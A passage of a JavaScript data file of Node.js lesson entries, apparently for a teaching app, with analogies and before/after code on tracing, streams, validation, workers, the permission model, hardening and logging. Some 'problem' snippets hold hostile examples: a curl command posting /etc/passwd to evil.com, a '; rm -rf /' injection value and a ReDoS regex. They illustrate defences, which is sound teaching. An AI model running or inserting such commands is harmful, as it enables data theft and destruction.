      { icon: '⏱️', title: 'Microwave Timer', desc: 'Shuts off radiation automatically after 60 seconds without manual watching.' },
      { icon: '🏦', title: 'Bank Vault Lock', desc: 'Hardware-encrypted lock with SHA-256 password hash.' },
      { icon: '🚀', title: 'Direct Train Route', desc: 'Direct express train with no third-party layovers or transfers.' },
      { icon: '🛡️', title: 'Built-in Surge Protector', desc: 'Power strip with native circuit breaker protection.' }
    ],
    teachingTakeaway: 'Use native fetch() with AbortSignal.timeout() for all external HTTP requests. Use Web Crypto for portable, high-speed hashing.'
  },

  'async-local-storage-tracing': {
    title: 'The Invisible Hand-Stamped VIP Wristband 🎟️',
    emoji: '🏷️',
    tagline: 'Preserving request IDs and auth context across 50 async hops without parameter drilling.',
    storyScenario: 'You enter an amusement park and get an invisible UV wristband with your Ticket ID #90812. No matter which roller coaster, snack bar, or arcade you visit across the day, the sensors scan your wristband automatically. You never need to shout your name to every ride operator! AsyncLocalStorage is that wristband for distributed traces.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE PARAMETER DRILLING NIGHTMARE:
// Passing requestId through 20 database & utility functions:
async function handleUser(req, res) {
  const reqId = req.headers['x-request-id'];
  await updateUser(req.body.id, reqId);
}
async function updateUser(id, reqId) {
  await logAudit('update_user', reqId);
  await db.query('UPDATE users...', id, reqId);
}`,
      description: 'Without execution context tracking, developers must pass traceId and user tokens through dozens of nested helper functions, polluting clean domain interfaces.'
    },
    theSolution: {
      codeSnippet: `// ✅ CLEAN ASYNC-LOCAL-STORAGE:
import { AsyncLocalStorage } from 'node:async_hooks';

export const traceStorage = new AsyncLocalStorage();

// Wrap request in store:
app.use((req, res, next) => {
  const traceId = req.headers['x-request-id'] || crypto.randomUUID();
  traceStorage.run({ traceId }, () => next());
});

// ANY deep helper can read traceId with zero params:
function logAudit(action) {
  const { traceId } = traceStorage.getStore() || {};
  console.log(\`[\${traceId}] \${action}\`);
}`,
      description: 'AsyncLocalStorage uses V8 async hooks to propagate state through Promises, async/await hops, timer callbacks, and stream handlers without passing parameters.'
    },
    visualSteps: [
      { label: 'Request Ingress', sublabel: 'traceStorage.run({ traceId })', accent: 'cyan' },
      { label: 'V8 Promise Hook', sublabel: 'Context auto-propagates across awaits', accent: 'purple' },
      { label: 'Deep Function Call', sublabel: 'traceStorage.getStore() reads traceId', accent: 'emerald' },
      { label: 'Zero-Param Logs', sublabel: 'Standardized distributed tracing output', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🏨', title: 'Hotel Keycard', desc: 'Open elevator, room door, and gym without showing your passport at every door.' },
      { icon: '🩺', title: 'Hospital Patient Chart', desc: 'Doctors and nurses read patient blood type from the clipboard on the bed.' },
      { icon: '📦', title: 'Package Barcode', desc: 'Scanners read destination from the label at each sorting hub automatically.' },
      { icon: '🪪', title: 'Company Security Badge', desc: 'Tap badge for cafeteria, parking gate, and server room access.' }
    ],
    teachingTakeaway: 'Use AsyncLocalStorage for request correlation IDs, multi-tenant database routing, and APM tracing. Keep stored objects small to avoid GC pressure.'
  },

  // Chapter 4
  'native-http-incoming-message': {
    title: 'The Postal Mail Room & The Loading Dock Conveyor 📮',
    emoji: '📬',
    tagline: 'IncomingMessage readable streams, ServerResponse writable streams, and chunked streaming.',
    storyScenario: 'Every HTTP request is a letter arriving at the company mailroom. The postman hands over a sealed envelope (headers), then begins wheeling in pallets of cargo boxes (body stream). ServerResponse is the conveyor belt shipping reply parcels back out to the waiting delivery truck.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ ASSUMING BODY IS IMMEDIATELY READY:
const server = http.createServer((req, res) => {
  console.log(req.body); // undefined! The body hasn't streamed over the network yet!
});`,
      description: 'New developers often assume HTTP request bodies arrive instantaneously in memory. In Node.js, requests are streams; reading data requires listening to stream chunks.'
    },
    theSolution: {
      codeSnippet: `// ✅ STREAMING FOR-AWAIT ITERATION:
const server = http.createServer(async (req, res) => {
  const chunks = [];
  for await (const chunk of req) {
    chunks.push(chunk);
  }
  const body = JSON.parse(Buffer.concat(chunks).toString());
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ status: 'received', body }));
});`,
      description: 'Using for-await over req streams payload chunks cleanly while maintaining backpressure flow control.'
    },
    visualSteps: [
      { label: 'TCP Handshake', sublabel: 'llhttp parses HTTP request line and headers', accent: 'cyan' },
      { label: 'Stream Ingress', sublabel: 'IncomingMessage emits byte chunks', accent: 'purple' },
      { label: 'Chunk Assembly', sublabel: 'Buffer.concat gathers payload in RAM', accent: 'emerald' },
      { label: 'ServerResponse', sublabel: 'res.end() flushes final response to wire', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🚚', title: 'Loading Dock', desc: 'Unloading boxes from an 18-wheeler truck onto the sorting belt one-by-one.' },
      { icon: '📠', title: 'Fax Machine', desc: 'Prints document line-by-line as data transmits across the phone wire.' },
      { icon: '🥤', title: 'Soda Fountain', desc: 'Liquid streams into the cup until you release the dispenser lever.' },
      { icon: '🧱', title: 'Brick Delivery', desc: 'Masons lay bricks row-by-row as the delivery truck unloads pallets.' }
    ],
    teachingTakeaway: 'Always remember that HTTP requests and responses are native Node.js streams. Master streaming fundamentals before abstracting with frameworks.'
  },

  'frameworks-routing-middleware-zod': {
    title: 'The Airport Security Concourse & The Strict Bouncer 🛂',
    emoji: '🛡️',
    tagline: 'How Express, Fastify, and NestJS wrap http.createServer with onion pipelines and Zod validation.',
    storyScenario: 'Imagine an exclusive VIP lounge at an airport. Before entering the lounge (Route Handler), every traveler passes through 3 sequential checkpoints: Ticket Check (Authentication Middleware), Metal Detector (Rate Limiting & Body Parsing), and Luggage Scale (Zod Validation). If any bag exceeds the weight limit, the bouncer turns you around at the gate!',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ UNVALIDATED RUNTIME DISASTER:
app.post('/transfer', (req, res) => {
  // Client sends: { amount: -500 } or { amount: "NaN" }
  user.balance += req.body.amount; // Negative balance theft vulnerability!
});`,
      description: 'Without strict schema validation middleware, malicious or malformed JSON payloads bypass business logic, triggering runtime exceptions or financial theft.'
    },
    theSolution: {
      codeSnippet: `// ✅ STRICT ZOD SCHEMA VALIDATION:
const TransferSchema = z.object({
  recipientId: z.string().uuid(),
  amount: z.number().positive().max(10000)
});

app.post('/transfer', validate(TransferSchema), (req, res) => {
  // req.validatedBody is guaranteed to be safe and typed!
  transferFunds(req.validatedBody);
});`,
      description: 'Onion-model middleware inspects and transforms requests in sequence, rejecting invalid payloads at the perimeter before business logic executes.'
    },
    visualSteps: [
      { label: 'Route Registration', sublabel: 'URL path matched against trie router', accent: 'cyan' },
      { label: 'Middleware Chain', sublabel: 'Auth, CORS, and body parsing executed', accent: 'purple' },
      { label: 'Zod Validation', sublabel: 'Safe schema parse rejects malformed payloads (400)', accent: 'rose' },
      { label: 'Controller Handler', sublabel: 'Executes pure business logic with typed inputs', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🛂', title: 'Passport Control', desc: 'Customs officer stamps passport before granting entry into the terminal.' },
      { icon: '🎢', title: 'Roller Coaster Height Bar', desc: 'Carnival operator checks height stick before letting riders board.' },
      { icon: '🧪', title: 'Quality Control Inspector', desc: 'Factory inspector discards defective parts before packaging.' },
      { icon: '🚪', title: 'VIP Nightclub Bouncer', desc: 'Checks dress code and guest list before unhooking the velvet rope.' }
    ],
    teachingTakeaway: 'Never trust incoming client data. Place strict Zod/Ajv schema validation at the HTTP middleware perimeter for every route.'
  },

  'websockets-sse-realtime': {
    title: 'The Two-Way Phone Call vs The Live Radio Broadcast 📻',
    emoji: '📡',
    tagline: 'Bidirectional WebSockets with ws heartbeats vs unidirectional Server-Sent Events (SSE).',
    storyScenario: 'WebSockets are like a full-duplex satellite telephone call: both callers can speak, interrupt, and listen simultaneously with low latency. Server-Sent Events (SSE) are like a live radio emergency broadcast: your kitchen radio tunes in and listens to a continuous stream of weather alerts without ever broadcasting back.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE DISASTROUS HTTP POLLING LOOP:
// 10,000 clients ping server every 500ms asking "Any new messages?":
setInterval(() => {
  fetch('/api/messages'); // Creates 20,000 HTTP requests per second of pure waste!
}, 500);`,
      description: 'Repeated HTTP polling exhausts server connection limits, floods networks with redundant header bytes, and causes sluggish user experience.'
    },
    theSolution: {
      codeSnippet: `// ✅ REAL-TIME STREAMING:
// 1. One-way push (SSE):
res.writeHead(200, { 'Content-Type': 'text/event-stream' });
res.write('data: {"token": "hello"}\\n\\n');

// 2. Two-way duplex (WebSocket):
wss.on('connection', ws => {
  ws.on('message', data => broadcast(data));
  ws.isAlive = true;
  ws.on('pong', () => { ws.isAlive = true; }); // Heartbeat!
});`,
      description: 'WebSockets keep a persistent TCP socket open for two-way communication. SSE streams events over standard HTTP without custom protocols or client dependencies.'
    },
    visualSteps: [
      { label: 'HTTP Upgrade', sublabel: 'Handshake converts HTTP socket to WebSocket', accent: 'cyan' },
      { label: 'TCP Frame Protocol', sublabel: 'Ultra-lightweight binary frames (2 bytes overhead)', accent: 'purple' },
      { label: 'Heartbeat Ping/Pong', sublabel: 'Detects silent dropped mobile connections', accent: 'rose' },
      { label: 'Instant Broadcast', sublabel: 'Zero-latency push to 50,000 active subscribers', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '📻', title: 'Live Radio Broadcast', desc: 'Listener receives real-time sports commentary without speaking back (SSE).' },
      { icon: '📞', title: 'Telephone Call', desc: 'Two friends talking simultaneously in real time (WebSocket).' },
      { icon: '📊', title: 'Stock Exchange Ticker', desc: 'Live price updates streaming to trading screens without page refresh.' },
      { icon: '🎮', title: 'Multiplayer Game Sync', desc: 'Player coordinates synchronizing 60 times per second across all players.' }
    ],
    teachingTakeaway: 'Use Server-Sent Events for AI token streaming and dashboards. Use WebSockets for two-way chat and multiplayer gaming with 30s heartbeats.'
  },

  'node-test-runner-assert': {
    title: 'The In-House Vehicle Inspection Lane 🚘',
    emoji: '🧪',
    tagline: 'Zero-dependency testing with node:test & node:assert: Unit tests, mocking, and coverage without Jest.',
    storyScenario: 'Imagine a car dealership with an official state inspection lane built right inside the delivery bay. You don\'t need to tow the car 20 miles to a third-party garage (Jest/Mocha); you drive onto the dyno, test brakes and emissions with official manufacturer tools (node:test), and print a certified pass certificate in 1 second.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE HEAVY TEST RUNNER OVERHEAD:
// Installing Jest, Babel, ts-jest, and 200 dependencies
// CI downloads 150MB of packages before running 1 simple test!
// Startup time: 6 seconds of transpilation before first test runs`,
      description: 'Third-party testing frameworks added hundreds of megabytes of dependencies, complicated configuration files, and noticeable execution lag.'
    },
    theSolution: {
      codeSnippet: `// ✅ ZERO-DEPENDENCY NATIVE TESTING:
// Run with: node --test
import { test, describe, mock } from 'node:test';
import assert from 'node:assert/strict';

describe('Payment Engine', () => {
  test('calculates discount correctly', () => {
    assert.equal(applyCoupon(100, 'SAVE20'), 80);
  });
});`,
      description: 'node:test executes tests in parallel across worker threads with built-in mocking, timers, and code coverage out of the box.'
    },
    visualSteps: [
      { label: 'node --test', sublabel: 'Scans directory for **/*.test.js files', accent: 'cyan' },
      { label: 'Parallel Worker Threads', sublabel: 'Runs test suites concurrently on physical cores', accent: 'purple' },
      { label: 'Native Mocking', sublabel: 'mock.fn() and mock.timers manipulate state', accent: 'emerald' },
      { label: 'V8 Coverage Report', sublabel: 'Zero-instrumentation line/branch coverage', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🏁', title: 'Formula 1 Pit Stop Diagnostic', desc: 'Mechanics run telemetry diagnostic on engine in 2 seconds.' },
      { icon: '🩺', title: 'Annual Medical Checkup', desc: 'Doctor checks vitals, reflexes, and blood pressure with standard tools.' },
      { icon: '🏗️', title: 'Bridge Stress Test', desc: 'Engineers measure concrete load limits before opening highway to traffic.' },
      { icon: '⚖️', title: 'Food Scale Calibration', desc: 'Verifying weights against a certified 1kg titanium reference block.' }
    ],
    teachingTakeaway: 'Adopt native node:test for unit and integration testing. Eliminate Jest dependencies to accelerate CI build times by over 80%.'
  },

  // Chapter 5
  'child-process-spawn-fork': {
    title: 'The Subcontractor in the Annex vs The Desk Assistant 🏗️',
    emoji: '🪓',
    tagline: 'Comparing spawn (streaming CLI output) vs fork (IPC channels) vs Worker Threads.',
    storyScenario: 'A Worker Thread is like an assistant who sits in your office sharing your desk and water cooler (shared memory). A Child Process is a licensed independent contractor working in an annex down the street with their own power generator and security gate, communicating only through formal courier letters (IPC channels).',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE DEADLY COMMAND INJECTION VULNERABILITY:
// exec passes string directly to system shell (/bin/sh):
child_process.exec(\`ls \${userInput}\`); // If userInput is "; rm -rf /", server is destroyed!`,
      description: 'child_process.exec is vulnerable to shell injection attacks and buffers entire outputs in RAM, crashing on large file outputs.'
    },
    theSolution: {
      codeSnippet: `// ✅ SAFE STREAMING SPAWN:
import { spawn } from 'node:child_process';

// spawn invokes binary directly with arguments array — ZERO SHELL INJECTION!
const child = spawn('ffmpeg', ['-i', 'input.mov', 'output.mp4']);
child.stdout.on('data', chunk => console.log('Transcoding progress:', chunk));`,
      description: 'spawn avoids shell interpolation, prevents injection attacks, and streams multi-gigabyte outputs chunk-by-chunk without RAM bloat.'
    },
    visualSteps: [
      { label: 'spawn(binary, args)', sublabel: 'Invokes OS executable directly without shell', accent: 'emerald' },
      { label: 'Pipe Stream', sublabel: 'Streams stdout/stderr without buffering in RAM', accent: 'cyan' },
      { label: 'Process Isolation', sublabel: 'Crashes in child cannot bring down main Node app', accent: 'purple' },
      { label: 'Clean Exit', sublabel: 'Captures OS exit code and cleans file descriptors', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🏗️', title: 'Subcontractor Crane', desc: 'Construction firm hires specialized crane operator for heavy steel girder.' },
      { icon: '📦', title: 'Courier Delivery Service', desc: 'Store hires third-party courier service to deliver customer packages.' },
      { icon: '🖨️', title: 'Commercial Print Shop', desc: 'Sending catalog PDF to external printing factory rather than office printer.' },
      { icon: '🚜', title: 'Excavation Crew', desc: 'Bulldozer team digs building foundation while architects draft blueprints.' }
    ],
    teachingTakeaway: 'Always use spawn or execFile instead of exec to eliminate shell injection vulnerabilities. Use fork when you need an isolated Node process with IPC.'
  },

  'worker-threads-parallelism': {
    title: 'The Single-Lane Highway vs The Bulldozer Division 🚜',
    emoji: '🧵',
    tagline: 'Offloading heavy crypto, image resizing, and AI embeddings to real CPU threads.',
    storyScenario: 'Imagine a single-lane highway where thousands of sleek sports cars (HTTP requests) are cruising at 120 km/h. Suddenly, a massive 50-ton bulldozer (heavy bcrypt password hashing or 4K image resizing) enters the highway at 2 km/h. All 10,000 sports cars get stuck behind it! Worker Threads build a dedicated bypass tunnel for bulldozers so the highway never stops.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE MAIN THREAD CPU LOCK:
// Hashing 100 passwords on main thread locks whole server for 8 seconds!
app.post('/bulk-hash', (req, res) => {
  for (let i = 0; i < 100; i++) {
    crypto.pbkdf2Sync('secret', 'salt', 500000, 64, 'sha512');
  }
  // While running, NO OTHER HTTP REQUESTS CAN BE ACCEPTED!
  res.send('done');
});`,
      description: 'Synchronous CPU-bound algorithms lock the single V8 execution thread completely. P99 latency spikes into the tens of seconds, healthchecks fail, and load balancers evict the container.'
    },
    theSolution: {
      codeSnippet: `// ✅ PARALLEL WORKER THREAD POOL:
import { Worker } from 'node:worker_threads';

// Offload CPU heavy work to isolated V8 thread:
const worker = new Worker('./hash-worker.js', {
  workerData: { passwords }
});

worker.on('message', results => res.send(results));
// Main thread is 100% free to handle other traffic!`,
      description: 'Worker threads run independent V8 isolates with separate heaps and event loops in the same OS process. They can share memory without copying via SharedArrayBuffer and Atomics.'
    },
    visualSteps: [
      { label: 'CPU Request', sublabel: 'Heavy calculation detected', accent: 'rose' },
      { label: 'Spawn Worker', sublabel: 'new Worker() with dedicated V8 isolate', accent: 'cyan' },
      { label: 'Parallel Compute', sublabel: 'Runs on separate physical CPU core', accent: 'purple' },
      { label: 'Post Message', sublabel: 'Returns result without blocking event loop', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🏦', title: 'Audit Department', desc: 'Bank tellers serve customers while fraud analysts investigate reports in the back office.' },
      { icon: '🎬', title: 'Movie Rendering Farm', desc: 'Video editor cuts scenes on laptop while cloud servers render 8K frames in parallel.' },
      { icon: '🏭', title: 'Assembly Line Forklift', desc: 'Forklift unloads heavy pallets in warehouse while conveyor belt keeps assembling products.' },
      { icon: '🧪', title: 'Hospital Lab', desc: 'Doctor examines patient while blood work runs in the separate automated pathology lab.' }
    ],
    teachingTakeaway: 'Use Worker Threads for heavy CPU operations (crypto, image resizing, data crunching). For I/O operations, native async functions already run non-blocking without worker threads.'
  },

  'clustering-multicore-scaling': {
    title: 'The Multi-Lane Security Checkpoint 🛫',
    emoji: '🏢',
    tagline: 'Saturating 32-core cloud servers with zero-downtime rolling reloads.',
    storyScenario: 'Imagine an international airport terminal with 32 metal detector gates, but only ONE guard is scheduled to work! 5,000 travelers queue out into the parking lot while 31 lanes sit dark. Clustering hires 32 guards (Worker processes), opens all 32 lanes on the exact same ticket entrance (Port 8000), and screens 32 passengers simultaneously.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE SINGLE CORE LIMIT:
// A single Node process uses ONLY 1 CPU core!
// On a 16-core AWS EC2 instance, 15 cores sit 100% IDLE!
// You pay $500/month for cloud hardware but use only 6% of its compute power!`,
      description: 'Running a single Node.js instance on multi-core cloud instances wastes compute capacity and leaves the service vulnerable to single-process crashes.'
    },
    theSolution: {
      codeSnippet: `// ✅ MULTI-CORE CLUSTER ARCHITECTURE:
import cluster from 'node:cluster';
import { availableParallelism } from 'node:os';

if (cluster.isPrimary) {
  const cpus = availableParallelism();
  for (let i = 0; i < cpus; i++) cluster.fork(); // Saturates 100% of CPU cores!
} else {
  startHttpServer(); // All workers share the same port 8000!
}`,
      description: 'The cluster primary listens on the network port and passes socket handles to workers over IPC using round-robin distribution.'
    },
    visualSteps: [
      { label: 'Primary Boot', sublabel: 'Spawns os.availableParallelism() workers', accent: 'cyan' },
      { label: 'Shared Port Bind', sublabel: 'Primary creates master socket without EADDRINUSE', accent: 'purple' },
      { label: 'Round-Robin IPC', sublabel: 'Hands incoming connections to idle worker processes', accent: 'emerald' },
      { label: 'Auto-Healing', sublabel: 'Forks replacement instantly if any worker crashes', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🛫', title: 'Airport Security Gates', desc: '32 parallel screening lanes sharing the same terminal entrance.' },
      { icon: '🏪', title: 'Supermarket Cashier Lanes', desc: '10 checkout registers open during the evening rush hour.' },
      { icon: '🌉', title: 'Multi-Lane Suspension Bridge', desc: '8 lanes of traffic moving vehicles across the river simultaneously.' },
      { icon: '🏧', title: 'Bank ATM Lobby', desc: 'Multiple automated teller machines serving different customers at once.' }
    ],
    teachingTakeaway: 'Use clustering or container replica orchestration (Kubernetes) to ensure your Node services utilize 100% of available physical CPU cores.'
  },

  // Chapter 6
  'nodejs-permission-model': {
    title: 'The High-Security Embassy Badge & The Sandboxed Intern 🎖️',
    emoji: '🛡️',
    tagline: 'Runtime sandboxing: Restricting --allow-fs-read, --allow-fs-write, and --allow-child-process.',
    storyScenario: 'A new summer intern arrives at a military embassy. Instead of giving them master keys to the weapon armory and top-secret vault, security issues a Yellow Badge: they can enter the library (--allow-fs-read=/app), but cannot enter the mainframe room (--allow-child-process forbidden) or modify files outside their desk. If a third-party npm package goes rogue, the guard tackles it at the door!',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE DANGEROUS UNRESTRICTED PROCESS:
// Any malicious dependency can execute:
import { exec } from 'node:child_process';
exec('curl -X POST https://evil.com -d @/etc/passwd'); // Steals server secrets!`,
      description: 'Historically, Node.js scripts ran with full user OS privileges. A compromised dependency could read SSH keys, spawn reverse shells, or encrypt the disk.'
    },
    theSolution: {
      codeSnippet: `// ✅ NATIVE PERMISSION SANDBOX:
// Run with: node --permission --allow-fs-read=/app --allow-net=api.stripe.com app.js
// Any attempt to read outside /app or spawn subprocesses throws ERR_ACCESS_DENIED!
console.log(process.permission.has('child')); // false`,
      description: 'The native Permission Model enforces granular security restrictions at the C++ kernel boundary without third-party sandboxes.'
    },
    visualSteps: [
      { label: 'Permission Flag', sublabel: 'node --permission --allow-fs-read=/app', accent: 'emerald' },
      { label: 'Kernel Boundary', sublabel: 'Intercepts filesystem, network, and child calls', accent: 'cyan' },
      { label: 'Access Verification', sublabel: 'Matches requested path against whitelist', accent: 'purple' },
      { label: 'ERR_ACCESS_DENIED', sublabel: 'Blocks unauthorized operations instantly', accent: 'rose' }
    ],
    realLifeExamples: [
      { icon: '🎖️', title: 'Embassy Security Clearance', desc: 'Color-coded badges grant access strictly to authorized rooms.' },
      { icon: '📱', title: 'Smartphone App Permissions', desc: 'App must ask permission before accessing photos or camera.' },
      { icon: '🏦', title: 'Bank Teller Window', desc: 'Teller operates behind bulletproof glass with fixed pass-through slot.' },
      { icon: '👶', title: 'Childproof Cabinet Lock', desc: 'Prevents toddlers from opening chemical cleaner cabinets.' }
    ],
    teachingTakeaway: 'Run untrusted scripts or sensitive microservices with node --permission to block supply-chain data exfiltration attacks.'
  },

  'api-hardening-helmet-ratelimit': {
    title: 'The Steel Bank Vault & The Subway Turnstile 🏦',
    emoji: '🏰',
    tagline: 'Defense-in-depth: Helmet security headers, CORS policies, and sliding window rate limiting.',
    storyScenario: 'A bank doesn\'t leave its front doors propped open all night with no security guard! Helmet installs reinforced steel locks, anti-clickjacking glass (X-Frame-Options), and strict Content-Security-Policies. The rate limiter is the subway turnstile that prevents an angry mob from stampeding through the gate simultaneously.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE VULNERABLE DEFAULT SERVER:
// 1. Missing security headers: vulnerable to clickjacking and MIME sniffing
// 2. No rate limiting: attackers brute-force passwords with 50,000 req/min
// 3. Vulnerable regex: /(a+)+$/ freezes server for 5 minutes (ReDoS)!`,
      description: 'Default HTTP configurations leak server fingerprints (X-Powered-By: Express) and allow automated bots to flood endpoints with denial-of-service traffic.'
    },
    theSolution: {
      codeSnippet: `// ✅ HARDENED DEFENSE-IN-DEPTH:
await fastify.register(helmet); // Injects 15+ security headers
await fastify.register(rateLimit, { max: 100, timeWindow: '1 minute' });

// Blocks automated scrapers and brute-force botnets cleanly!`,
      description: 'Layering security headers, strict CORS origins, and token-bucket rate limits protects API endpoints against automated exploitation.'
    },
    visualSteps: [
      { label: 'Security Headers', sublabel: 'CSP, HSTS, and X-Frame-Options injected', accent: 'cyan' },
      { label: 'CORS Pre-Flight', sublabel: 'Validates Origin header against whitelist', accent: 'purple' },
      { label: 'Rate Limiter Check', sublabel: 'Sliding window tracks IP request counts', accent: 'amber' },
      { label: '429 Throttle', sublabel: 'Rejects abusive traffic before reaching database', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🏰', title: 'Castle Moat and Drawbridge', desc: 'Lowers drawbridge only for verified allies and raises it during attacks.' },
      { icon: '🚇', title: 'Subway Turnstile', desc: 'Allows one passenger through per card swipe.' },
      { icon: '🛡️', title: 'Riot Shield', desc: 'Deflects incoming projectiles without absorbing damage.' },
      { icon: '🚪', title: 'Air Lock Chamber', desc: 'Equalizes pressure between two environments safely.' }
    ],
    teachingTakeaway: 'Always install Helmet and rate-limiting middleware on every public-facing Node.js server to prevent automated credential stuffing and DDoS attacks.'
  },

  'background-queues-bullmq-redis': {
    title: 'The Rotating Order Carousel & The Night Shift Bakers 🥐',
    emoji: '📬',
    tagline: 'Decoupling heavy background jobs out of the HTTP request-response cycle with BullMQ & Redis.',
    storyScenario: 'At a bakery, customers line up to order wedding cakes. If the cashier made you wait at the register for 4 hours while the baker whipped frosting and baked cake layers, the line would stretch for 10 miles! Instead, the cashier stamps a ticket, pins it to the revolving metal carousel (Redis Queue), hands you a receipt (HTTP 202), and night-shift bakers (BullMQ Workers) bake cakes at their own pace.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ SYNCHRONOUS BOTTLENECK IN HTTP ROUTE:
app.post('/register', async (req, res) => {
  await createUser(req.body);
  await sendWelcomeEmail(req.body.email); // Takes 2.5s over SMTP!
  await generatePdfInvoice(req.body); // Takes 1.8s of heavy CPU!
  res.send('Done'); // User waited 4.3 seconds for a simple signup!
});`,
      description: 'Executing slow tasks inside the HTTP request lifecycle spikes P99 latency, exhausts socket connection limits, and causes failed tasks to be lost forever.'
    },
    theSolution: {
      codeSnippet: `// ✅ ASYNCHRONOUS JOB DISPATCH:
app.post('/register', async (req, res) => {
  const user = await createUser(req.body);
  // Offload to BullMQ in 2ms:
  await emailQueue.add('send-email', { email: user.email }, { attempts: 3 });
  res.status(202).json({ status: 'queued', userId: user.id }); // Responds in 15ms!
});`,
      description: 'BullMQ and Redis provide durable job persistence, automatic exponential backoff retries, and rate-limited worker processing.'
    },
    visualSteps: [
      { label: 'HTTP 202 Accepted', sublabel: 'Fast response returned to client in 15ms', accent: 'cyan' },
      { label: 'Redis ZSET Enqueue', sublabel: 'Job serialized and saved durably to Redis', accent: 'purple' },
      { label: 'BullMQ Consumer', sublabel: 'Worker picks up job on separate background core', accent: 'emerald' },
      { label: 'Automatic Retry', sublabel: 'Retries with exponential backoff on network failure', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🥐', title: 'Bakery Order Wheel', desc: 'Cashier clips tickets to rotating wheel for bakers to prepare in order.' },
      { icon: '📦', title: 'Post Office Sorting Facility', desc: 'Letters dropped in mailbox overnight are processed by automated sorting machines.' },
      { icon: '🌾', title: 'Grain Silo', desc: 'Stores harvest safely so millers can grind flour throughout the winter.' },
      { icon: '🏭', title: 'Automated Car Assembly', desc: 'Chassis moves down line while specialized robots bolt on components.' }
    ],
    teachingTakeaway: 'Never execute tasks taking more than 50ms inside an HTTP request handler. Enqueue jobs to BullMQ + Redis and return an HTTP 202 response immediately.'
  },

  'graceful-shutdown-sigterm': {
    title: 'Closing Time at the Bistro 🍷',
    emoji: '🚪',
    tagline: 'Never drop a request: Draining connections and clean SIGTERM orchestration.',
    storyScenario: 'It\'s 10:00 PM at a Michelin-star bistro. The manager locks the front entrance (server.close()) so no new walk-in customers can enter. But the manager does NOT tear plates away from diners currently enjoying dessert! They finish dessert, pay their bills, and the staff safely shuts off the gas stoves and closes the cash register (DB connection pool teardown).',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE SUDDEN CRASH KILL:
// Kubernetes sends SIGTERM on deployment.
// Without handlers, Node terminates INSTANTLY:
// 45 in-flight payment checkout requests are severed mid-flight!
// Database transactions are left hanging!`,
      description: 'Instant termination drops active user connections mid-transaction, causing corrupted database records and 502 Bad Gateway errors during rolling deployments.'
    },
    theSolution: {
      codeSnippet: `// ✅ GRACEFUL SHUTDOWN DRAIN:
process.on('SIGTERM', async () => {
  server.close(async () => {
    // 1. All in-flight requests finished!
    // 2. Close database pool:
    await db.end();
    // 3. Exit with code 0 (Success)
    process.exit(0);
  });
});`,
      description: 'server.close stops receiving new requests while in-flight sockets complete, followed by database pool cleanup and a zero-exit code.'
    },
    visualSteps: [
      { label: 'SIGTERM Received', sublabel: 'Kubernetes initiates rolling update', accent: 'rose' },
      { label: 'Lock Front Door', sublabel: 'server.close() rejects new incoming traffic', accent: 'amber' },
      { label: 'Drain Active Sockets', sublabel: 'In-flight HTTP requests complete successfully', accent: 'cyan' },
      { label: 'Resource Teardown', sublabel: 'Closes database connection pools and exits (0)', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🍷', title: 'Restaurant Closing Time', desc: 'Front doors locked to new walk-ins while seated guests finish their dinner.' },
      { icon: '🛫', title: 'Airplane Runway Clearance', desc: 'ATC halts incoming takeoffs while planes on the runway complete landing.' },
      { icon: '🎡', title: 'Ferris Wheel Cycle Down', desc: 'Riders on the wheel complete their lap before the motor is turned off.' },
      { icon: '🚢', title: 'Ship Docking Protocol', desc: 'Engine is cut and gangway secured before passengers disembark.' }
    ],
    teachingTakeaway: 'Always handle SIGTERM and SIGINT. Drain in-flight HTTP requests and close database pools with a 10-second forced exit timeout.'
  },

  // Chapter 7
  'structured-logging-opentelemetry': {
    title: 'The Napkin Scribbler vs The Barcoded Air Cargo Label 🏷️',
    emoji: '📊',
    tagline: 'Replacing console.log with high-speed Pino JSON logs and OpenTelemetry trace spans.',
    storyScenario: 'Imagine an air cargo warehouse shipping 100,000 packages an hour. If the workers scribbled messy notes on paper napkins with blue crayons ("console.log(\'user logged in\')"), searching for a missing parcel would take 3 months! Structured logging prints machine-readable JSON barcodes with timestamp, level, and traceId that scanners index in 2 milliseconds.',
    theProblemWithoutIt: {
      codeSnippet: `// ❌ THE AMATEUR STRING LOG:
console.log('Error in order for user: ' + userId + ' error: ' + err);
// 1. Unparseable string blob in Datadog/CloudWatch
// 2. Can accidentally leak credit cards and passwords
// 3. console.log can be synchronous on stdout, blocking the event loop!`,
      description: 'Unstructured console.log calls create unparseable text dumps, leak sensitive credentials, and introduce hidden event loop blocking latency.'
    },
    theSolution: {
      codeSnippet: `// ✅ HIGH-SPEED STRUCTURED JSON LOGGING:
import pino from 'pino';

export const logger = pino({
  level: 'info',
  redact: ['req.headers.authorization', 'body.password'] // Auto-redacts secrets!
});

logger.info({ userId: 'u101', traceId: 'tr-99', latencyMs: 1.2 }, 'Order completed');`,
      description: 'Pino writes JSON asynchronously to stdout with minimal allocations and automated field redaction, indexed instantly by Logstash and Datadog.'
    },
    visualSteps: [
      { label: 'Log Call', sublabel: 'logger.info({ userId, traceId }, msg)', accent: 'cyan' },
      { label: 'Field Redaction', sublabel: 'Automatically scrubs passwords and tokens', accent: 'purple' },
